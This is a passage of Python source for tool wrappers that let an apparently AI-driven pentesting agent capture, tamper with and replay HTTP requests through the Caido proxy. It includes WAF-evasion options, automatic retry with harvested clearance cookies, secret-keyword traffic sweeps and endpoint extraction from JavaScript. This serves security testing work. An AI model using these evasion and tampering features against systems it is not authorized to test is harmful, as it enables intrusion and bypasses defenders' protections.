"""Caido proxy host-side @function_tool wrappers around caido_api.py."""

from __future__ import annotations

import asyncio
import dataclasses
import functools
import json
import logging
import re
import secrets
import time
import urllib.parse
from dataclasses import is_dataclass
from datetime import datetime
from typing import TYPE_CHECKING, Any, Literal

from agents import RunContextWrapper, function_tool
from caido_sdk_client import BaseError

from metis.runtime.caido_handle import CaidoBootstrapHandle
from metis.tools.callbacks.tools import (
    get_recorded_hits,
    register_callback_route,
)
from metis.tools.nullish import clean_optional
from metis.tools.primitives.tools import add_primitive
from metis.tools.proxy import caido_api, evasion


logger = logging.getLogger(__name__)


if TYPE_CHECKING:
    from collections.abc import Awaitable, Callable

    from caido_sdk_client import Client

    from metis.tools.proxy.caido_api import (
        RequestPart,
        SitemapDepth,
        SortBy,
        SortOrder,
    )
else:
    from metis.tools.proxy.caido_api import (  # noqa: TC001
        RequestPart,
        SitemapDepth,
        SortBy,
        SortOrder,
    )


ScopeAction = Literal["get", "list", "create", "update", "delete"]

# All agents in a scan share one host-side Caido client whose GraphQL transport
# is not concurrency-safe (parallel calls raise "Transport is already
# connected"). Serialize every host-side proxy call through this lock.
_CAIDO_CALL_LOCK = asyncio.Lock()


async def _ctx_client(ctx: RunContextWrapper | None) -> Client | None:
    if ctx is None:
        return None
    inner: dict[str, Any] = (
        ctx.context if hasattr(ctx, "context") and isinstance(ctx.context, dict) else {}
    )
    client: Client | CaidoBootstrapHandle | None = inner.get("caido_client")
    if isinstance(client, CaidoBootstrapHandle):
        try:
            return await client.get()
        except Exception:  # noqa: BLE001
            logger.warning("Caido bootstrap failed; proxy tools unavailable", exc_info=True)
            return None
    return client


async def _call[T](client: Client, fn: Callable[[Client], Awaitable[T]]) -> T:
    """Run ``fn`` against the shared client, serialized under ``_CAIDO_CALL_LOCK``."""
    async with _CAIDO_CALL_LOCK:
        return await fn(client)


_REQUEST_EXISTS_QUERY = "query RequestExists($id: ID!) { request(id: $id) { id } }"
_REQUEST_EXISTS_ATTEMPTS = 2


async def _request_exists(client: Client, request_id: str) -> bool:
    data = await client.graphql.query(_REQUEST_EXISTS_QUERY, {"id": request_id})
    return bool(data) and data.get("request") is not None


async def existing_request_ids(
    ctx: RunContextWrapper,
    request_ids: list[str],
) -> set[str]:
    """Return request IDs that exist in the current Caido project."""
    if not request_ids:
        return set()

    client = await _ctx_client(ctx)
    if client is None:
        raise RuntimeError("Caido client is not available")

    # Request IDs are not an HTTPQL field, so each one is resolved by id. Only
    # the id is selected: pulling the raw request and response bodies just to
    # learn whether a row exists is what made this time out on busy projects.
    existing: set[str] = set()
    for request_id in request_ids:
        for attempt in range(1, _REQUEST_EXISTS_ATTEMPTS + 1):
            try:
                exists = await _call(
                    client,
                    functools.partial(_request_exists, request_id=request_id),
                )
            except Exception:
                if attempt == _REQUEST_EXISTS_ATTEMPTS:
                    raise
                continue
            if exists:
                existing.add(request_id)
            break
    return existing


def _to_tool_json(value: Any) -> Any:
    """Recursively convert SDK dataclasses/Pydantic objects to tool JSON values."""
    if value is None or isinstance(value, str | int | float | bool):
        return value
    if isinstance(value, bytes):
        try:
            return value.decode("utf-8", errors="replace")
        except Exception:  # noqa: BLE001
            return value.hex()
    if isinstance(value, datetime):
        return value.isoformat()
    if is_dataclass(value) and not isinstance(value, type):
        return {k: _to_tool_json(v) for k, v in dataclasses.asdict(value).items()}
    if hasattr(value, "model_dump"):
        return _to_tool_json(value.model_dump())
    if isinstance(value, dict):
        return {str(k): _to_tool_json(v) for k, v in value.items()}
    if isinstance(value, list | tuple | set):
        return [_to_tool_json(v) for v in value]
    return str(value)


def _no_client() -> str:
    return json.dumps(
        {"success": False, "error": "Caido client not available in run context"},
        ensure_ascii=False,
        default=str,
    )


def _err(name: str, exc: Exception) -> str:
    # Caido-side failures (timeouts, bad filters, ...) are returned to the model, not our bugs.
    if isinstance(exc, BaseError):
        logger.warning("%s failed", name, exc_info=True)
    else:
        logger.exception("%s failed", name)
    return json.dumps(
        {"success": False, "error": f"{name} failed: {exc}"},
        ensure_ascii=False,
        default=str,
    )


@function_tool(timeout=120)
async def list_requests(
    ctx: RunContextWrapper,
    httpql_filter: str | None = None,
    first: int = 50,
    after: str | None = None,
    sort_by: SortBy = "timestamp",
    sort_order: SortOrder = "desc",
    scope_id: str | None = None,
) -> str:
    """List captured HTTP requests from the Caido proxy with HTTPQL filtering.

    Caido HTTPQL syntax (operators differ by field type):

    - **Integer fields** (``resp.code``, ``req.port``, ``id``,
      ``roundtrip``) — ``eq``, ``gt``, ``gte``, ``lt``, ``lte``, ``ne``.
      Examples: ``resp.code.eq:200``, ``resp.code.gte:400``,
      ``req.port.eq:443``.
    - **Text/byte fields** (``req.method``, ``req.host``, ``req.path``,
      ``req.query``, ``req.ext``, ``req.raw``) — ``regex``, ``cont``
      (substring), ``eq``. Examples: ``req.method.eq:"POST"``,
      ``req.path.cont:"/api/"``, ``req.host.regex:".*\\.example\\.com"``.
    - **Date fields** (``req.created_at``) — ``gt``, ``lt`` with ISO
      timestamps: ``req.created_at.gt:"2024-01-01T00:00:00Z"``.
    - **Combine** with ``AND`` / ``OR``: ``req.method.eq:"POST" AND
      resp.code.gte:400``.
    - **Special**: ``source:intercept`` (only intercepted requests),
      ``preset:"name"``.

    For sitemap-style tree traversal use HTTPQL filters: drill into a
    host with ``req.host.eq:"example.com"`` then narrow paths with
    ``req.path.cont:"/api/"``.

    Pagination is cursor-based. Pass the ``end_cursor`` from the
    ``page_info`` of one call as ``after`` to the next.

    Notes:

    - HTTPQL has **no ``NOT`` operator**. Use the negated form of the
      operator instead: ``ne``, ``ncont``, ``nlike``, ``nregex``
      (e.g. ``req.path.ncont:"/static"`` to exclude static paths).
    - String values **must be quoted**; integer values **must not**.
      ``resp.code.eq:200`` is right; ``resp.code.eq:"200"`` is a parse
      error. Same rule for ``cont`` / ``regex`` strings.
    - A bare quoted string searches both ``req.raw`` and ``resp.raw``,
      handy for sensitive-data sweeps:
      ``"password" OR "secret" OR "api_key"``.

    Args:
        httpql_filter: Caido HTTPQL query (optional).
        first: Number of entries to return (default 50).
        after: Cursor from a previous response's ``page_info.end_cursor``.
        sort_by: One of ``timestamp`` / ``host`` / ``method`` / ``path``
            / ``status_code`` / ``response_time`` / ``response_size``
            / ``source``.
        sort_order: ``asc`` or ``desc``.
        scope_id: Restrict to a Caido scope (managed via ``scope_rules``).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()

    httpql_filter = clean_optional(httpql_filter)
    after = clean_optional(after)
    scope_id = clean_optional(scope_id)

    try:
        connection = await _call(
            client,
            lambda client: caido_api.list_requests_with_client(
                client,
                httpql_filter=httpql_filter,
                first=first,
                after=after,
                sort_by=sort_by,
                sort_order=sort_order,
                scope_id=scope_id,
            ),
        )

        entries = []
        for edge in connection.edges:
            req = edge.node.request
            resp = edge.node.response
            response_payload: dict[str, Any] | None = None
            if resp is not None:
                response_payload = {
                    "id": resp.id,
                    "status_code": resp.status_code,
                    "length": resp.length,
                    "created_at": resp.created_at.isoformat(),
                }
                # Caido populates ``roundtripTime`` for some traffic sources
                # and leaves it as ``0`` for others (notably proxy captures
                # of upstream env-routed traffic). Surface the value only
                # when it's actually measured so the model doesn't waste
                # tokens reading a zero field on every entry.
                if resp.roundtrip_time:
                    response_payload["roundtrip_ms"] = resp.roundtrip_time
            entries.append(
                {
                    "cursor": edge.cursor,
                    "request": {
                        "id": req.id,
                        "host": req.host,
                        "port": req.port,
                        "method": req.method,
                        "path": req.path,
                        "query": req.query,
                        "is_tls": req.is_tls,
                        "created_at": req.created_at.isoformat(),
                    },
                    "response": response_payload,
                },
            )

        return json.dumps(
            {
                "success": True,
                "entries": entries,
                "page_info": {
                    "has_next_page": connection.page_info.has_next_page,
                    "has_previous_page": connection.page_info.has_previous_page,
                    "start_cursor": connection.page_info.start_cursor,
                    "end_cursor": connection.page_info.end_cursor,
                },
            },
            ensure_ascii=False,
            default=str,
        )
    except Exception as exc:  # noqa: BLE001
        return _err("list_requests", exc)


@function_tool(timeout=60)
async def view_request(
    ctx: RunContextWrapper,
    request_id: str,
    part: RequestPart = "request",
    search_pattern: str | None = None,
    page: int = 1,
    page_size: int = 50,
) -> str:
    """View a captured request or its response, optionally regex-searched.

    Two modes:

    - **With** ``search_pattern`` (compact regex hits) — returns up to 20
      matches with ``before`` / ``after`` context and position. Useful
      for hunting reflected input, leaked URLs, hidden parameters.
    - **Without** ``search_pattern`` (full content with line pagination)
      — returns the page of raw content plus ``has_more`` flag.

    Common search patterns:

    - API endpoints: ``/api/[a-zA-Z0-9._/-]+``
    - URLs: ``https?://[^\\s<>"']+``
    - Query parameters: ``[?&][a-zA-Z0-9_]+=([^&\\s<>"']+)``
    - Specific input reflection: search for the value you submitted.

    Args:
        request_id: Request ID from ``list_requests``.
        part: ``"request"`` or ``"response"``.
        search_pattern: Optional regex; switches the response shape to
            compact hits.
        page: 1-indexed page number (only when no ``search_pattern``).
        page_size: Lines per page.
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()

    try:
        result = await _call(
            client,
            lambda client: caido_api.get_request_with_client(client, request_id, part=part),
        )
        if result is None:
            return json.dumps(
                {"success": False, "error": f"Request {request_id} not found"},
                ensure_ascii=False,
                default=str,
            )

        raw_bytes = (
            result.request.raw
            if part == "request"
            else (result.response.raw if result.response is not None else None)
        )
        if raw_bytes is None:
            return json.dumps(
                {
                    "success": False,
                    "error": f"No raw {part} for {request_id}",
                },
                ensure_ascii=False,
                default=str,
            )
        content = raw_bytes.decode("utf-8", errors="replace")

        if search_pattern:
            return json.dumps(
                _format_search_hits(content, search_pattern),
                ensure_ascii=False,
                default=str,
            )

        return json.dumps(
            _format_text_page(content, page=page, page_size=page_size),
            ensure_ascii=False,
            default=str,
        )
    except Exception as exc:  # noqa: BLE001
        return _err("view_request", exc)


def _format_search_hits(content: str, pattern: str) -> dict[str, Any]:
    try:
        regex = re.compile(pattern)
    except re.error as exc:
        return {"success": False, "error": f"Invalid regex: {exc}"}

    hits = []
    for match in regex.finditer(content):
        start, end = match.span()
        before = content[max(0, start - 40) : start]
        after = content[end : end + 40]
        hits.append(
            {
                "match": match.group(0),
                "position": start,
                "before": before,
                "after": after,
            },
        )
        if len(hits) >= 20:
            break

    return {"success": True, "hits": hits, "total_hits": len(hits)}


def _format_text_page(content: str, *, page: int, page_size: int) -> dict[str, Any]:
    lines = content.splitlines()
    max_line_len = max((len(line) for line in lines[:10]), default=0)
    # Detect minified or single-line bundle to avoid dumping megabytes on page 1
    if (len(lines) <= 5 and len(content) > 10_000) or max_line_len > 10_000:
        chars_per_page = 4000
        total_chars = len(content)
        total_pages = max(1, (total_chars + chars_per_page - 1) // chars_per_page)
        start_char = max(0, (page - 1) * chars_per_page)
        end_char = min(total_chars, start_char + chars_per_page)
        page_slice = content[start_char:end_char]
        return {
            "success": True,
            "minified_content": True,
            "warning": (
                "File appears to be minified (very long lines or single-line bundle). "
                "Paginated by character windows (4000 chars/page) to prevent LLM context "
                "saturation. Use search_pattern in view_request or extract_endpoints_from_js "
                "for targeted extraction."
            ),
            "content": page_slice,
            "page": page,
            "page_size": page_size,
            "chars_per_page": chars_per_page,
            "total_chars": total_chars,
            "total_pages": total_pages,
            "has_more": end_char < total_chars,
        }

    start = max(0, (page - 1) * page_size)
    end = start + page_size
    return {
        "success": True,
        "content": "\n".join(lines[start:end]),
        "page": page,
        "page_size": page_size,
        "total_lines": len(lines),
        "has_more": end < len(lines),
    }


async def _attempt_waf_recovery_replay(
    client: Client,
    components: dict[str, Any],
    mods: dict[str, Any],
    full_url: str,
    modified: dict[str, Any],
    diff: dict[str, Any],
    baseline_parsed: dict[str, Any] | None,
) -> dict[str, Any] | None:
    """Attempt automated retry of replayed request with harvested clearance cookies."""
    waf_block = (
        (diff.get("waf_detection") or diff.get("waf_block"))
        if isinstance(diff, dict)
        else None
    )
    if not waf_block or not waf_block.get("blocked_by_waf"):
        return None
    target_hostname = urllib.parse.urlparse(modified["url"]).hostname or ""
    clearance = caido_api.get_origin_clearance_cookies(target_hostname)
    curr_cookie_hdr = modified.get("headers", {}).get("Cookie", "")
    if not clearance or all(k in curr_cookie_hdr for k in clearance):
        return None

    retry_mods = dict(mods)
    retry_cookies = dict(retry_mods.get("cookies") or {})
    retry_cookies.update(clearance)
    retry_mods["cookies"] = retry_cookies
    retried = caido_api.apply_modifications(components, retry_mods, full_url)
    retry_conn, retry_raw = caido_api.build_raw_request(
        method=retried["method"],
        url=retried["url"],
        headers=retried["headers"],
        body=retried["body"],
        preserve_framing=bool(retried.get("preserve_framing", False)),
        raw_headers=retried.get("raw_headers"),
    )
    retry_replay = await caido_api.replay_send_raw(
        client, raw=retry_raw, connection=retry_conn
    )
    retry_parsed = caido_api.parse_raw_response(retry_replay.get("response_raw"))
    retry_diff = caido_api.compute_response_diff(
        baseline_parsed,
        retry_parsed,
        retry_mods,
    )
    retry_status = int(retry_parsed.get("status_code") or 0) if retry_parsed else 0
    retry_waf = (
        (retry_diff.get("waf_detection") or retry_diff.get("waf_block"))
        if isinstance(retry_diff, dict)
        else None
    )
    if retry_status not in (403, 406, 429, 503) or not retry_waf:
        if retry_diff is None:
            retry_diff = {}
        retry_diff["waf_recovered"] = True
        retry_diff["recovered_with_telemetry_cookies"] = list(clearance.keys())
        retry_replay["diff_from_baseline"] = retry_diff
        return retry_replay
    return None


@function_tool(timeout=120, strict_mode=False)
async def repeat_request(
    ctx: RunContextWrapper,
    request_id: str,
    modifications: dict[str, Any] | None = None,
) -> str:
    """Repeat a captured request, optionally patching individual fields.

    The standard pentesting workflow with this tool:

    1. ``agent-browser`` (via ``exec_command``) or live target traffic
       → request gets captured by Caido.
    2. ``list_requests`` → find the request ID you want to manipulate.
    3. ``repeat_request`` → send a modified version (auth-bypass test,
       payload injection, parameter tampering).

    Mirrors the manual "browse → capture → modify → test" flow used in
    real pentesting. Inherits everything from the original request
    (headers, cookies, auth, method, URL) and overlays only the fields
    you specify in ``modifications``.

    Args:
        request_id: ID of the original request (from ``list_requests``).
        modifications: Patch dict. Recognized keys:

            - ``method`` — override the HTTP verb (e.g. ``POST``, ``PUT``, ``DELETE``).
            - ``url`` — replace the URL.
            - ``params`` — dict of query-string keys to add/update (supports list values for HPP).
            - ``headers`` — dict of headers to add/update.
            - ``raw_headers`` — list of ``(name, value)`` tuples appended verbatim.
            - ``preserve_framing`` — if ``True``, do not recalculate ``Content-Length`` or strip TE.
            - ``body`` — replace the body string entirely.
            - ``cookies`` — dict of cookies to add/update.
            - ``transmute_zone`` — convert parameter zone (``"json"``, ``"multipart"``, or
              ``"form"``) to transmute query parameters into a POST body for WAF evasion.
            - ``charset`` — optional charset override (e.g. ``"utf-8"``, ``"ibm500"``) for
              Content-Type header encoding evasion.
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()
    mods = modifications or {}

    async def _do(client: Client) -> dict[str, Any] | None:
        result = await caido_api.get_request_with_client(client, request_id, part="request")
        if result is None or result.request.raw is None:
            return None
        original = result.request
        raw_str = result.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        full_url = caido_api.full_url_from_components(original, components, mods)
        modified = caido_api.apply_modifications(components, mods, full_url)
        connection, raw = caido_api.build_raw_request(
            method=modified["method"],
            url=modified["url"],
            headers=modified["headers"],
            body=modified["body"],
            preserve_framing=bool(modified.get("preserve_framing", False)),
            raw_headers=modified.get("raw_headers"),
        )
        replay = await caido_api.replay_send_raw(client, raw=raw, connection=connection)
        baseline_resp_raw = (
            result.response.raw
            if getattr(result, "response", None) is not None
            else None
        )
        baseline_parsed = caido_api.parse_raw_response(baseline_resp_raw)
        replay_parsed = caido_api.parse_raw_response(replay.get("response_raw"))
        diff = caido_api.compute_response_diff(
            baseline_parsed,
            replay_parsed,
            mods,
        )
        recovered = await _attempt_waf_recovery_replay(
            client=client,
            components=components,
            mods=mods,
            full_url=full_url,
            modified=modified,
            diff=diff or {},
            baseline_parsed=baseline_parsed,
        )
        if recovered is not None:
            return recovered
        replay["diff_from_baseline"] = diff
        return replay

    try:
        replay = await _call(client, _do)
        if replay is None:
            return json.dumps(
                {"success": False, "error": f"Request {request_id} not found"},
                ensure_ascii=False,
                default=str,
            )
        return _format_replay_tool_result(replay)
    except Exception as exc:  # noqa: BLE001
        return _err("repeat_request", exc)


def _format_replay_tool_result(replay: dict[str, Any]) -> str:
    response = caido_api.parse_raw_response(replay.get("response_raw"))
    payload: dict[str, Any] = {
        "success": replay["status"] == "DONE",
        "status": replay["status"],
        "session_id": replay["session_id"],
        "request_id": replay.get("request_id"),
        "elapsed_ms": replay["elapsed_ms"],
        "response": response,
    }
    if replay.get("diff_from_baseline") is not None:
        payload["diff_from_baseline"] = replay["diff_from_baseline"]
        waf_diff = replay["diff_from_baseline"].get("waf_detection")
        if waf_diff:
            payload["blocked_by_waf"] = True
            payload["waf_detection"] = waf_diff
        anom_diff = replay["diff_from_baseline"].get("runtime_anomalies")
        if anom_diff:
            payload["high_impact_anomaly_detected"] = True
            payload["runtime_anomalies"] = anom_diff
    elif response:
        waf = caido_api.detect_waf_block(
            int(response.get("status_code") or 0),
            response.get("headers"),
            str(response.get("body") or ""),
        )
        if waf:
            payload["blocked_by_waf"] = True
            payload["waf_detection"] = waf
        anom = caido_api.detect_runtime_anomalies(
            int(response.get("status_code") or 0),
            response.get("headers"),
            str(response.get("body") or ""),
        )
        if anom:
            payload["high_impact_anomaly_detected"] = True
            payload["runtime_anomalies"] = anom
    if replay.get("error"):
        payload["error"] = replay["error"]
    return json.dumps(payload, ensure_ascii=False, default=str)


@function_tool(timeout=60)
async def list_sitemap(
    ctx: RunContextWrapper,
    scope_id: str | None = None,
    parent_id: str | None = None,
    depth: SitemapDepth = "DIRECT",
    page: int = 1,
) -> str:
    """Browse Caido's hierarchical sitemap of proxied traffic.

    Caido aggregates every captured request into a tree:
    ``DOMAIN`` → ``DIRECTORY`` (path segments) → ``REQUEST`` →
    ``REQUEST_BODY`` / ``REQUEST_QUERY`` (variant per body/query shape).
    Use this to understand the discovered attack surface, locate
    promising directories, and pick endpoints worth deeper testing.

    Workflow:
    - Start with no ``parent_id`` to list root domains (scoped by
      ``scope_id`` if you only care about in-scope hosts).
    - Pick an entry where ``has_descendants=true`` and pass its ``id``
      as ``parent_id`` to drill in. ``depth="DIRECT"`` returns only
      immediate children; ``"ALL"`` flattens the full subtree.
    - Hand any ``id`` to ``view_sitemap_entry`` for the full record
      and recent matching requests.

    Args:
        scope_id: Limit roots to a Caido scope (only used when
            ``parent_id`` is omitted). Manage scopes via ``scope_rules``.
        parent_id: Entry ID to expand; omit for root domains.
        depth: ``"DIRECT"`` (immediate children) or ``"ALL"``
            (recursive subtree). Only meaningful with ``parent_id``.
        page: 1-indexed page (30 entries per page).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()
    scope_id = clean_optional(scope_id)
    parent_id = clean_optional(parent_id)
    try:
        payload = await _call(
            client,
            lambda client: caido_api.list_sitemap_with_client(
                client,
                scope_id=scope_id,
                parent_id=parent_id,
                depth=depth,
                page=page,
            ),
        )
        return json.dumps(payload, ensure_ascii=False, default=str)
    except Exception as exc:  # noqa: BLE001
        return _err("list_sitemap", exc)


@function_tool(timeout=60)
async def view_sitemap_entry(
    ctx: RunContextWrapper,
    entry_id: str,
) -> str:
    """Get full detail for a sitemap entry plus its recent requests.

    Returns the entry's metadata, the primary request shape
    (method/path/response if any), and the most recent 30 related
    requests that fall under this entry. Pair with ``list_sitemap`` to
    pick the ``entry_id``.

    Args:
        entry_id: ID from ``list_sitemap`` (or any nested entry).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()
    try:
        payload = await _call(
            client,
            lambda client: caido_api.view_sitemap_entry_with_client(client, entry_id),
        )
        return json.dumps(payload, ensure_ascii=False, default=str)
    except Exception as exc:  # noqa: BLE001
        return _err("view_sitemap_entry", exc)


@function_tool(timeout=60)
async def scope_rules(
    ctx: RunContextWrapper,
    action: ScopeAction,
    allowlist: list[str] | None = None,
    denylist: list[str] | None = None,
    scope_id: str | None = None,
    scope_name: str | None = None,
) -> str:
    """CRUD on Caido scope rules (allow/deny patterns).

    Scopes filter which traffic Caido tools see. Use them to focus on a
    target, exclude noisy assets (CDNs, static files), or define a
    bug-bounty allowlist.

    Pattern semantics:

    - Glob wildcards: ``*`` (any), ``?`` (single), ``[abc]`` (one of),
      ``[a-z]`` (range), ``[^abc]`` (none of).
    - **Empty allowlist = allow all domains.**
    - **Denylist always overrides allowlist.**

    Common denylist for noisy static assets:
    ``["*.gif", "*.jpg", "*.png", "*.css", "*.js", "*.ico", "*.svg",
    "*woff*", "*.ttf"]``.

    Each scope has a unique id usable as ``scope_id`` in
    ``list_requests``.

    Args:
        action:

            - ``list`` — return all scopes.
            - ``get`` — single scope by ``scope_id``.
            - ``create`` — needs ``scope_name``, optionally
              ``allowlist`` / ``denylist``.
            - ``update`` — needs ``scope_id`` + ``scope_name``;
              allowlist / denylist replace the previous values.
            - ``delete`` — needs ``scope_id``.

        allowlist: Domain patterns to include (e.g.
            ``["*.example.com", "api.test.com"]``).
        denylist: Patterns to exclude.
        scope_id: Required for ``get`` / ``update`` / ``delete``.
        scope_name: Required for ``create`` / ``update``.
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()

    try:
        if action == "list":
            scopes = await _call(client, caido_api.scope_list)
            return json.dumps(
                {"success": True, "scopes": [_to_tool_json(s) for s in scopes]},
                ensure_ascii=False,
                default=str,
            )
        if action == "get":
            if not scope_id:
                return json.dumps(
                    {"success": False, "error": "Scope_id is required for action='get'"},
                    ensure_ascii=False,
                    default=str,
                )
            scope = await _call(client, lambda client: caido_api.scope_get(client, scope_id))
            return json.dumps(
                {"success": True, "scope": _to_tool_json(scope)},
                ensure_ascii=False,
                default=str,
            )
        if action == "create":
            if not scope_name:
                return json.dumps(
                    {"success": False, "error": "Scope_name is required for action='create'"},
                    ensure_ascii=False,
                    default=str,
                )
            scope = await _call(
                client,
                lambda client: caido_api.scope_create(
                    client, name=scope_name, allowlist=allowlist, denylist=denylist
                ),
            )
            return json.dumps(
                {"success": True, "scope": _to_tool_json(scope)},
                ensure_ascii=False,
                default=str,
            )
        if action == "update":
            if not scope_id or not scope_name:
                return json.dumps(
                    {
                        "success": False,
                        "error": "Scope_id and scope_name are required for action='update'",
                    },
                    ensure_ascii=False,
                    default=str,
                )
            scope = await _call(
                client,
                lambda client: caido_api.scope_update(
                    client, scope_id, name=scope_name, allowlist=allowlist, denylist=denylist
                ),
            )
            return json.dumps(
                {"success": True, "scope": _to_tool_json(scope)},
                ensure_ascii=False,
                default=str,
            )
        if not scope_id:
            return json.dumps(
                {"success": False, "error": "Scope_id is required for action='delete'"},
                ensure_ascii=False,
                default=str,
            )
        await _call(client, lambda client: caido_api.scope_delete(client, scope_id))
        return json.dumps(
            {
                "success": True,
                "deleted": scope_id,
                "message": f"Scope {scope_id} deleted",
            },
            ensure_ascii=False,
            default=str,
        )
    except Exception as exc:  # noqa: BLE001
        return _err("scope_rules", exc)


_STATIC_EXTENSIONS = (
    ".png",
    ".jpg",
    ".jpeg",
    ".gif",
    ".svg",
    ".webp",
    ".ico",
    ".woff",
    ".woff2",
    ".ttf",
    ".eot",
    ".css",
    ".map",
)

_ENDPOINT_PATTERNS = [
    re.compile(
        r"""(?:"|'|`)(/(?:api|v[0-9]+|rest|graphql|auth|users|admin|internal|webhook|v1|v2|v3|oauth|public)[a-zA-Z0-9_\-./?=&%#[\]]*)["'`]"""
    ),
    re.compile(
        r"""(?:"|'|`)(/(?:[a-zA-Z0-9_\-]+/){1,}[a-zA-Z0-9_\-]+(?:\.[a-zA-Z0-9]+)?)["'`]"""
    ),
    re.compile(
        r"""(?:path|page|url|endpoint|route)\s*[:=]\s*["'`](/[a-zA-Z0-9_\-./?=&%#[\]]*)["'`]"""
    ),
]

_TEMPLATE_LITERAL_PATTERN = re.compile(
    r"""`(/+(?:api|v[0-9]+|rest|graphql|auth|users|admin|internal|webhook|v1|v2|v3|oauth|public)[^`\r\n]{1,160})`"""
)
_CONCAT_ENDPOINT_PATTERN = re.compile(
    r"""(?:"|')(/+(?:api|v[0-9]+|rest|graphql|auth|users|admin|internal|webhook|v1|v2|v3|oauth|public)[a-zA-Z0-9_\-./]*)(?:"|')\s*\+\s*[a-zA-Z0-9_$.()]+\s*(?:\+\s*(?:"|')([a-zA-Z0-9_\-./?=&%#]*)(?:"|'))?"""
)

_AXIOS_CALL_PATTERN = re.compile(
    r"""\b(?:axios|api|client|http|httpClient)\s*\.\s*(get|post|put|patch|delete)\s*\(\s*(?:["']((?:/api/|/v[0-9]+/|/rest/|/admin/|/internal/|/users/|/auth/|/graphql/)[^"'`\s,)]*)["'](?:\s*(\+)\s*[a-zA-Z0-9_$.()]+\s*(?:\+\s*["']([^"']*)["'])?)?|`((?:/api/|/v[0-9]+/|/rest/|/admin/|/internal/|/users/|/auth/|/graphql/)[^`\r\n]{1,160})`)\s*(?:,\s*([^)]*))?\s*\)""",
    re.IGNORECASE,
)
_FETCH_CALL_PATTERN = re.compile(
    r"""\bfetch\s*\(\s*(?:["']((?:/api/|/v[0-9]+/|/rest/|/admin/|/internal/|/users/|/auth/|/graphql/)[^"'`\s,)]*)["'](?:\s*(\+)\s*[a-zA-Z0-9_$.()]+\s*(?:\+\s*["']([^"']*)["'])?)?|`((?:/api/|/v[0-9]+/|/rest/|/admin/|/internal/|/users/|/auth/|/graphql/)[^`\r\n]{1,160})`)\s*(?:,\s*([^)]+))?\s*\)""",
    re.IGNORECASE,
)


def _resolve_call_site_endpoint(
    prefix_str: str | None,
    suffix_str: str | None,
    template_str: str | None,
    has_concat: bool,
    base_url: str | None,
) -> str:
    if template_str:
        raw_ep = re.sub(r"\$\{[^}]+\}", "{param}", template_str).rstrip(".,;)'\"`")
    elif prefix_str:
        prefix = prefix_str.rstrip("/")
        if suffix_str:
            clean_s = suffix_str if suffix_str.startswith(("/", "?")) else f"/{suffix_str}"
            raw_ep = f"{prefix}/{{param}}{clean_s}".rstrip(".,;)'\"`")
        elif has_concat:
            raw_ep = f"{prefix}/{{param}}".rstrip(".,;)'\"`")
        else:
            raw_ep = prefix.rstrip(".,;)'\"`")
    else:
        return ""

    if not raw_ep.startswith("/") or raw_ep.startswith("//"):
        return ""
    if any(raw_ep.lower().endswith(ext) for ext in _STATIC_EXTENSIONS):
        return ""
    return urllib.parse.urljoin(base_url, raw_ep) if base_url else raw_ep

_JS_RESERVED_KEYS = frozenset(
    {
        "true",
        "false",
        "null",
        "undefined",
        "method",
        "headers",
        "body",
        "credentials",
        "mode",
        "cache",
        "redirect",
        "referrer",
        "params",
        "query",
        "data",
    }
)


def _extract_keys_from_object_literal(snippet: str) -> list[str]:
    """Extract candidate property names from a JavaScript object literal or call argument."""
    if not snippet:
        return []
    keys: set[str] = set()
    for m in re.finditer(r"""\b([a-zA-Z0-9_\-]{2,32})\s*:""", snippet):
        key = m.group(1).strip()
        if key.lower() not in _JS_RESERVED_KEYS and not key.isdigit():
            keys.add(key)
    for m in re.finditer(r"""(?<=[{,\s])([a-zA-Z0-9_\-]{2,32})(?=\s*[,}])""", snippet):
        key = m.group(1).strip()
        if key.lower() not in _JS_RESERVED_KEYS and not key.isdigit():
            keys.add(key)
    return sorted(keys)[:20]

_BUILD_MANIFEST_ROUTE_KEYS = re.compile(
    r"""["'](/[a-zA-Z0-9_\-./?[\]%#]*)["']\s*:\s*\["""
)
_NEXT_DATA_SCRIPT_PATTERN = re.compile(
    r"""<script\s+id=["']__NEXT_DATA__["'][^>]*>(.*?)</script>""",
    re.DOTALL | re.IGNORECASE,
)
_IGNORED_NEXTJS_ROUTES = frozenset(
    {"/_app", "/_error", "/_document", "/404", "/500"}
)


def _extract_nested_array(content: str, start_index: int) -> str:
    bracket_pos = content.find("[", start_index)
    if bracket_pos == -1:
        return ""
    depth = 0
    in_quote = None
    for i in range(bracket_pos, min(len(content), bracket_pos + 100_000)):
        char = content[i]
        if in_quote:
            if char == in_quote and content[i - 1] != "\\":
                in_quote = None
        elif char in ("'", '"', "`"):
            in_quote = char
        elif char == "[":
            depth += 1
        elif char == "]":
            depth -= 1
            if depth == 0:
                return content[bracket_pos + 1 : i]
    return ""


def _extract_nextjs_sorted_pages(content: str) -> set[str]:
    sp_idx = content.find("sortedPages")
    if sp_idx == -1:
        return set()
    discovered: set[str] = set()
    array_content = _extract_nested_array(content, sp_idx)
    for match in re.finditer(r"""["'](/[a-zA-Z0-9_\-./?[\]%#]*)["']""", array_content):
        route = match.group(1).strip()
        if route not in _IGNORED_NEXTJS_ROUTES and not route.startswith("/_next"):
            discovered.add(route)
    return discovered


def _extract_nextjs_build_keys(content: str) -> set[str]:
    if "__BUILD_MANIFEST" not in content:
        return set()
    discovered: set[str] = set()
    for match in _BUILD_MANIFEST_ROUTE_KEYS.finditer(content):
        route = match.group(1).strip()
        if route not in _IGNORED_NEXTJS_ROUTES and not route.startswith("/_next"):
            discovered.add(route)
    return discovered


def _extract_nextjs_ssg_manifest(content: str) -> set[str]:
    ssg_idx = content.find("__SSG_MANIFEST")
    if ssg_idx == -1:
        return set()
    discovered: set[str] = set()
    array_content = _extract_nested_array(content, ssg_idx)
    for match in re.finditer(r"""["'](/[a-zA-Z0-9_\-./?[\]%#]*)["']""", array_content):
        route = match.group(1).strip()
        if route not in _IGNORED_NEXTJS_ROUTES and not route.startswith("/_next"):
            discovered.add(route)
    return discovered


def _extract_nextjs_data_script(content: str) -> set[str]:
    discovered: set[str] = set()
    for match in _NEXT_DATA_SCRIPT_PATTERN.finditer(content):
        try:
            data = json.loads(match.group(1).strip())
            if isinstance(data, dict):
                page = data.get("page")
                if (
                    page
